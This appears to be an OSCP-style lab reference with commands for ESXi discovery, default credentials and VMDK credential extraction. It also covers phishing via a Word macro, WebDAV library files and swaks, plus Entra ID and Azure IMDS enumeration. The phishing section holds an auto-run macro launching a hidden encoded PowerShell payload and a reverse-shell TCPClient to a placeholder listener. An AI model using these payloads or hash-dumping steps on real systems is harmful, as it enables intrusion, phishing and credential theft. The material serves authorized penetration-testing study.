---
title: "Additional lab topics"
tags: [oscp, reference]
---

# Additional lab topics

[Practice methodology](../../README.md#practice-exam-workflow) · [Reference index](00-Reference-Index.md)

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options. This collection includes general lab material; inclusion does not establish exam permission. See [exam rules](../../README.md#exam-rules).

## Virtualization & Hypervisor Attacks

> Research section covering lateral movement from guest VMs to ESXi hypervisor management interfaces via network misconfiguration — relevant to flat/poorly segmented networks.

### ESXi Management Interface Ports

| Port | Service |
| --- | --- |
| 443 | vSphere Web Client / HTTPS API |
| 902 | VMware ESXi (VMRC / datastore) |
| 5989 | CIM (WBEM / hardware monitoring) |
| 8080 | vSphere SDK / HTTP API |
| 9080 | io-tunneld (older ESXi) |

### Reachability Check from Guest VM

```bash
# Identify ESXi host IP (often the default gateway of the VM segment)
ip route    # show routes and default gateway
ip neigh    # show ARP neighbor table

# Port check against ESXi management interface
for port in 443 902 5989 8080; do                                                                                      # loop through ESXi management ports
    timeout 1 bash -c "</dev/tcp/<ESXi_IP>/$port" 2>/dev/null && echo "Port $port OPEN" || echo "Port $port closed"    # test one TCP port
done                                                                                                                   # finish port checks

nc -zv <ESXi_IP> 443 902 5989 8080             # check ESXi management ports
nmap -sT -p 443,902,5989,8080 <ESXi_IP> -Pn    # scan ESXi management ports
```

### ESXi Fingerprinting

```bash
# Confirm ESXi via HTTP headers / banner
curl -k -I https://<ESXi_IP>/     # fetch HTTPS headers
curl -k https://<ESXi_IP>/ui/     # vSphere HTML5 UI
curl -k https://<ESXi_IP>/sdk/    # vSphere SDK endpoint

# CIM/WBEM enumeration (port 5989)
curl -k https://<ESXi_IP>:5989/    # probe CIM/WBEM endpoint

# Version disclosure
curl -sk https://<ESXi_IP>/host/environ    # check ESXi environment disclosure
```

### vCenter Discovery

```bash
# vCenter is often on a separate management network — look for:
# - Different IP from ESXi host
# - Port 443 with vCenter-specific paths

curl -k https://<TARGET>/ui/                # probe vSphere Client
curl -k https://<TARGET>/vsphere-client/    # probe legacy Flash client
curl -k https://<TARGET>/rest/              # probe vSphere REST API
curl -k https://<TARGET>/sdk/               # probe SOAP API

# Enumerate via DNS
dig vcenter.<DOMAIN>                     # resolve common vCenter hostname
dig @<DNS_IP> _vlso._tcp.<DOMAIN> SRV    # query vCenter lookup service SRV
```

### ESXi Default Credentials

```
root:(blank)
root:vmware
root:password
root:Admin@123
dcui:(blank)
```

### ESXi Authentication (if creds obtained)

```bash
# Login via API
curl -k -u 'root:<PASSWORD>' https://<ESXi_IP>/sdk/    # authenticate to ESXi SOAP API

# PowerCLI (Windows)
Connect-VIServer -Server <ESXi_IP> -User root -Password <PASSWORD>    # connect PowerCLI to ESXi
Get-VM                                                                # list virtual machines
Get-Datastore                                                         # list datastores
```

### VMDK Exposure

```bash
# If datastore is accessible (port 902 or NFS/CIFS shares exposed)
# List datastores via API
curl -k -u 'root:<PASSWORD>' https://<ESXi_IP>/sdk/ --data '<SOAP_ENVELOPE>'    # send SOAP request to ESXi

# Mount VMDK locally for offline analysis
# On Linux (vmware-vdiskmanager or qemu-nbd):
sudo modprobe nbd                                   # load network block device module
sudo qemu-nbd -r -c /dev/nbd0 /path/to/disk.vmdk    # attach VMDK read-only
sudo mount /dev/nbd0p1 /mnt/vmdk                    # mount VMDK partition

# Extract credential files from Windows VMDK
ls /mnt/vmdk/Windows/System32/config/                                    # SAM, SYSTEM, SECURITY
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL    # dump hashes from mounted hives
```

### Blast Radius Assessment

```bash
# From ESXi access — enumerate all VMs
# Via esxcli (if SSH enabled on ESXi)
ssh root@<ESXi_IP>                     # SSH to ESXi host
esxcli vm process list                 # list running VMs
esxcli storage filesystem list         # list ESXi filesystems
vim-cmd vmsvc/getallvms                # list registered VMs
vim-cmd vmsvc/power.getstate <VMID>    # check VM power state

# Snapshot enumeration (may contain credential material)
vim-cmd vmsvc/snapshot.get <VMID>                 # list VM snapshots
find /vmfs/volumes/ -name "*.vmem" 2>/dev/null    # VM memory snapshots
find /vmfs/volumes/ -name "*.vmsn" 2>/dev/null    # VM suspend files
```

### ESXi Network Misconfiguration Context

```bash
# On guest VM — check if management VLAN is reachable
# Signs of flat network: ESXi mgmt IP is in same /24 as guest VM
# or gateway IP responds on port 443/902

# Test from guest VM
traceroute <ESXi_IP>       # check hop distance to ESXi
arp -n | grep <ESXi_IP>    # check local ARP visibility

# If ESXi is directly adjacent (1 hop), network is likely flat/unsegmented
```

---

## Social Engineering Tools

### Microsoft Office Word Macro (Phishing)

```vba
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim Str As String
    ' Paste base64-encoded powershell payload split into 50-char chunks:
    Str = Str + "powershell.exe -nop -w hidden -e JABjAGwAaQBlAG4Ad"
    ' ...
    CreateObject("Wscript.Shell").Run Str
End Sub
```

```bash
# Encode payload (pwsh)
$Text = '$client = New-Object System.Net.Sockets.TCPClient("<LHOST>",<LPORT>);...'    # define PowerShell payload
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)                              # convert payload to UTF-16LE bytes
[Convert]::ToBase64String($Bytes)                                                     # base64 encode payload
```

### Windows Library Files (WebDAV Phishing)

```bash
pip3 install wsgidav                                                         # install WebDAV server
wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /PATH/TO/webdav/    # host anonymous WebDAV share
```

```xml
<!-- config.Library-ms -->
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<searchConnectorDescriptionList>
<searchConnectorDescription>
<simpleLocation><url>http://<LHOST></url></simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

```bash
# Send phishing email with attachment
swaks --server <RHOST> -t <EMAIL> --from <EMAIL> --header "Subject: Staging Script" --body <FILE>.txt --attach @<FILE> --suppress-data -ap    # send test email with attachment
```

---

## Assessment Concepts

- A penetration test models realistic attacker behavior under agreed constraints, validates selected flaws through controlled testing, and explains the resulting business risk. A vulnerability assessment identifies and ranks issues without exploitation; a security audit checks against a stated standard.
- Common phases are reconnaissance, scanning, exploitation, and post-exploitation. Post-exploitation work can include situational awareness, privilege escalation, credential access, discovery, lateral movement, collection, and (only when authorized) exfiltration. Red teams test detection and response; purple teams connect offensive tests to defensive improvements.
- Classify exploits by target: a service-side exploit attacks a network-listening service; a client-side exploit targets software that consumes attacker-controlled content and often needs user interaction; a local privilege-escalation exploit starts from existing access and seeks higher local privileges.
- A threat is an actor or event that can cause harm; a vulnerability is a weakness a threat may exploit. Risk is commonly assessed from likelihood and impact, then prioritized against business context.
- The "Rule of 2" is a software-risk heuristic: risk rises when a component combines untrusted input, an unsafe implementation language, and no sandbox. It is a review prompt, not proof that a vulnerability exists.
- Application control limits which software may execute. Policies may use file path, publisher/signature, or file hash; check the actual enforcement mode and rule scope rather than assuming a product name means execution is blocked.
- Scope is a boundary, not merely a target list. If the test is limited to server-side applications, keep validation on in-scope server behavior; do not expand to client-side activity or unrelated infrastructure.
- Rules of engagement should cover automated blocking or shunning. Coordinate source-address exceptions or a response process so an automated defense does not unexpectedly stop the assessment or disrupt other users.
- Record evidence as findings are identified. The introduction communicates objectives and agreed scope; the findings section prioritizes validated results and remediation. Move bulky supporting data to an appendix and link to it from the finding.

## Microsoft Entra ID / Azure Identity

- On-premises AD DS and Microsoft Entra ID both use groups to organize access, but their identity objects and authorization models are not interchangeable. Entra ID uses directory roles and Azure resource RBAC; on-premises AD DS uses domain security groups, ACLs, and Kerberos/NTLM-based domain services.
- Global Administrator is a high-privilege Entra directory role; it is comparable in impact to Domain Admin but controls a different identity plane. AD FS is a federation service; `/adfs/ls/` is a common sign-in path, and the `idpinitiatedsignon.aspx` page may identify an exposed IdP-initiated sign-in endpoint.
- In OAuth 2.0 authorization-code flow, the client redeems the code for tokens. The resource API validates an access token addressed to it and applies its scopes/roles; the client generally should not validate an API access token itself. A JWT has header, claims/payload, and signature sections; base64url encoding is not encryption.
- Microsoft Entra Smart Lockout distinguishes familiar and unfamiliar sign-in locations and can integrate with hybrid deployments using password hash synchronization or pass-through authentication. The feature is enabled by default; custom settings require an eligible Entra license. See [Microsoft's Smart Lockout guidance](https://learn.microsoft.com/en-us/azure/active-directory/authentication/howto-password-smart-lockout).
- The `/common/GetCredentialType` sign-in precheck can reveal whether a username is recognized and which identity-provider path applies. Course examples use `IfExistsResult` values 1 (not found), 0 (recognized with managed/Entra sign-in), and 5 or 6 (recognized with a non-Microsoft/federated path). Treat these as response clues, not a password check; endpoint behavior and values can change.
- Azure CLI (`az`) is cross-platform; Azure PowerShell provides cmdlets for PowerShell environments. With an authorized identity that has the required VM permissions, the CLI can enumerate VMs or invoke a run command:

```bash
az vm list -o table -d
az vm run-command invoke --command-id RunPowerShellScript --name <VM_NAME> --resource-group <RESOURCE_GROUP> --script 'whoami'
```

- Azure CLI's MSAL cache and any access/refresh tokens on a host are credential material. Their storage and protection depend on the OS and CLI version; use the current tool documentation when locating a cache.
- Azure VMs expose an Instance Metadata Service (IMDS) on link-local `169.254.169.254`. In an authorized cloud test, the metadata endpoint can reveal instance configuration and identity information; requests require the `Metadata: true` header.

```bash
curl -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
```

- AADInternals is a PowerShell module set for Entra ID/Azure AD research and administration. `AADIntPTASpy` is a high-impact PTA-agent interception technique described in course material; understand the credential-capture impact and detection requirements before including it in an authorized test plan.
